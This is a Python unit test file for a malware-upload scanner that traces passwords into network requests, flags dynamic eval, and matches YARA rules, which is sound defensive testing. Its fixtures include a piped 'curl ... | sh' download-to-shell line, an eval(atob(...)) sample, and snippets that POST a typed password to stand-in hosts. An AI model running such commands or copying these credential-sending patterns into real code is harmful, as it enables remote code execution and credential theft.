from pathlib import Path
from tempfile import TemporaryDirectory
from unittest import TestCase
from unittest.mock import patch

from ai.llm_review import evidence_context
from scanners.documents.python_password_flow import password_flow_note
from scanners.documents.python_scan import MAX_SOURCE_BYTES, scan_python, source_language
from core.scan_outcomes import detection_answer, review_gap
from core.scan_service import check_upload
from scanners.yara_scan import match_content


class PythonScanTests(TestCase):
    def test_password_follows_local_methods_into_an_urllib_request(self):
        data = b"""from getpass import getpass as ask
from urllib.parse import urlencode
from urllib.request import Request, build_opener
BASE = 'http://login.example.invalid'
class Client:
    def __init__(self):
        self.opener = build_opener()
    def send(self, request):
        return self.opener.open(request)
    def login(self, password):
        payload = urlencode([('pass', password)]).encode()
        request = Request(f'{BASE}/private', data=payload, method='POST')
        return self.send(request)
client = Client()
if not client.login(ask()):
    print('could not log in')
"""
        result = scan_python(data)
        self.assertEqual(result["status"], "suspicious")
        self.assertEqual(result["password_trace"]["flows"], [{
            "source_line": 15, "request_line": 12, "send_line": 9,
            "host": "login.example.invalid", "scheme": "HTTP", "method": "POST",
        }])
        self.assertNotIn("/private", password_flow_note(result["password_trace"]["flows"][0]))

    def test_requests_tracks_only_transmitted_values(self):
        data = b"""from requests import post as send
def authenticate(secret, host):
    return send(host, json={'password': secret})
password = input('Password: ')
authenticate(password, 'https://accounts.example.invalid/path')
send('https://other.example.invalid', timeout=password)
"""
        result = scan_python(data)
        self.assertEqual(result["status"], "completed")
        self.assertEqual([flow["host"] for flow in result["password_trace"]["flows"]], ["accounts.example.invalid"])

    def test_reports_unresolved_host_without_inventing_a_destination(self):
        data = b"""from getpass import getpass
from os import getenv
import httpx
password = getpass()
httpx.Client().post(getenv('LOGIN_URL'), data={'password': password})
"""
        flow, = scan_python(data)["password_trace"]["flows"]
        self.assertIsNone(flow["host"])
        self.assertIsNone(flow["scheme"])

    def test_building_a_request_without_sending_does_not_count_as_a_flow(self):
        data = b"""from getpass import getpass
from urllib.request import Request
import requests
password = getpass()
body = {'pass': password, 'note': 'hello'}
Request('https://example.invalid', data=body)
requests.post('https://example.invalid', data=body['note'])
"""
        self.assertEqual(scan_python(data)["password_trace"]["flows"], [])

    def test_source_observations_reach_the_review_without_a_malware_warning(self):
        data = b"from getpass import getpass as prompt\nfrom urllib.request import Request\nprompt()\nRequest('https://example.invalid')\n"
        with (
            TemporaryDirectory() as directory,
            patch("core.scan_service.scan_with_clamav", return_value=({"status": "clear", "signature": None}, {})),
            patch("core.scan_service.generate_report", return_value=(None, "")),
        ):
            result = check_upload(data, db_path=Path(directory) / "entries.sqlite3", filename="fixture.py")
        self.assertEqual(result["python"]["status"], "completed")
        self.assertEqual([item["line"] for item in result["python"]["observations"]], [3, 4])
        self.assertEqual(detection_answer(result)[:2], ("success", "Chưa phát hiện mã độc"))
        self.assertIn("Chưa quan sát tệp khi chạy", review_gap(result))
        context = evidence_context(result)
        self.assertEqual(context.finding_sources, {"PYTHON"})
        self.assertNotIn("example.invalid", str(context.facts))

    def test_dynamic_input_is_reported_but_comments_and_shadowed_calls_are_ignored(self):
        self.assertEqual(scan_python(b"eval(input())")["status"], "suspicious")
        self.assertEqual(scan_python(b"# eval(input())\nprint('hello')")["status"], "completed")
        self.assertEqual(scan_python(b"def eval(value): return value\neval(input())")["status"], "completed")

    def test_invalid_or_oversize_python_is_partial(self):
        for data in (b"def", b"#" * (MAX_SOURCE_BYTES + 1)):
            with self.subTest(length=len(data)):
                source_result = scan_python(data)
                result = {"status": "no_match", "antivirus": {"status": "clear"}, "pe_state": "unsupported",
                          "source_language": "Python", "python": source_result}
                level, title, reason = detection_answer(result)
                self.assertEqual((level, title), ("warning", "Quét chưa đầy đủ"))
                self.assertIn(source_result["detail"], reason)

    def test_other_scripts_use_general_rules_in_the_same_scan(self):
        self.assertEqual(source_language("demo.js", b"// example"), "JavaScript")
        self.assertEqual(source_language("demo", b"#!/usr/bin/env python3"), "Python")
        for data, rule in (
            (b"eval(atob('QQ=='))", "Script_JavaScript_Eval_Decoded_Text"),
            (b"curl https://example.invalid/script | sh\n", "Script_Shell_Download_To_Interpreter"),
        ):
            with self.subTest(rule=rule):
                self.assertIn(rule, {item.rule for item in match_content(data, data=data)})
